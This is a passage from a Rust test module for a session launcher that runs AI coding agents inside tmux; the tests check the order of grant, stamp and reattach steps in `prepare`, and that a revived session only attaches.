        let none = plan(true, &mark(NONCE, Some(GRANT)), None, &|_| true, &|_| true);
        assert!(none.verdict == Reattach::Create && !none.stamps);
    }

    /// `prepare` reads the stamp before it grants, grants only on a create
    /// and never mints on a reattach; the grant stamps the new session.
    #[test]
    fn prepare_grants_only_on_a_create() {
        let source = include_str!("../launch_prep.rs");
        let start = source.find("pub async fn prepare(").expect("prepare");
        let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
        let plan = body.find("local_session_plan(").expect("the stamp is read");
        let grant = body.find("root_mcp::grant_lanes(").expect("the grant");
        assert!(plan < grant, "the verdict comes first");
        assert_eq!(body.matches("root_mcp::grant_lanes(").count(), 1, "one grant site");
        let gate = body.find("if verdict == Reattach::Create || reviving {").expect("the grant is behind the verdict");
        assert!(gate < grant && grant - gate < 200, "grant_lanes is the first thing a create (or a revival) does");
        assert!(body.contains("tokens().adopt("), "a live reattach re-keys the held grant");
        assert!(body.contains("opts.mcp_mark = Some(mark);"), "a created session is stamped");
        assert!(body.contains("let mut mcp_stale = verdict == Reattach::Stale && !reviving;"), "a stale verdict reaches the launch");
        // A revival swaps after the fence stamped the push binding, keeps
        // nothing fresh in the session's environment, and decides the
        // stale flag from what came back.
        let fence = body.find("stamp_push_fence_scope(").expect("the push binding's fence scope");
        let revive = body.find("reattach::revive(").expect("the revival");
        assert!(fence < revive, "identities are compared once every binding is final");
        assert!(body.contains("mcp_stale = outcome.lost;"));
        let strip = body.find("if reviving {").expect("the fresh tokens are stripped");
        assert!(revive < strip && body[strip..].contains("opts.env.remove(*var);"));
        assert!(body.contains("reattach::stamp_grant(&opts.env)"), "a stamp names a revivable lane first");
    }

    /// R3 (finding 4): a revival only attaches. `prepare` makes a
    /// reviving launch attach-only, and on tmux an attach-only launch's
    /// argv is the attach client's, so a session that ended since the
    /// listing is never created again as a fresh agent without a token.
    #[test]
    fn a_revival_only_attaches() {
        let source = include_str!("../launch_prep.rs");
        let start = source.find("pub async fn prepare(").expect("prepare");
        let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
        let reviving = body.find("let reviving = revive_row.is_some();").expect("the revival verdict");
        let attach_only = body.find("host_attach_only |= reviving;").expect("a revival is attach-only");
        assert!(reviving < attach_only);
        let wrap = body.find("mux.wrap(&mut opts);").expect("the tmux wrap");
        let swap = body.find("attach_only_client(&mut opts, mux.as_ref());").expect("the attach-only argv");
        assert!(wrap < swap, "the wrap's argv is what gets replaced");

        let mux = crate::services::session_mux::tmux::TmuxMux::isolated("r3-attach-only");
        let launch = || -> PtyOptions {
            serde_json::from_value(serde_json::json!({ "id": "p:a", "cmd": "tmux", "args": ["new-session", "-A", "-s", "s1", "claude"],
                "cwd": "", "cols": 80, "rows": 24, "tmux_session": "s1" }))
            .unwrap()
        };
        let mut opts = launch();
        opts.mux_wrapped = true;
        attach_only_client(&mut opts, &mux);
        assert!(!opts.args.iter().any(|a| a == "new-session" || a == "-A"), "{:?}", opts.args);
        assert!(opts.args.ends_with(&["attach-session".to_string(), "-t".into(), "=s1".into()]), "{:?}", opts.args);
        // Not wrapped by a mux: nothing to swap.
        let mut plain = launch();
        attach_only_client(&mut plain, &mux);
        assert_eq!(plain.args[0], "new-session");
    }
}
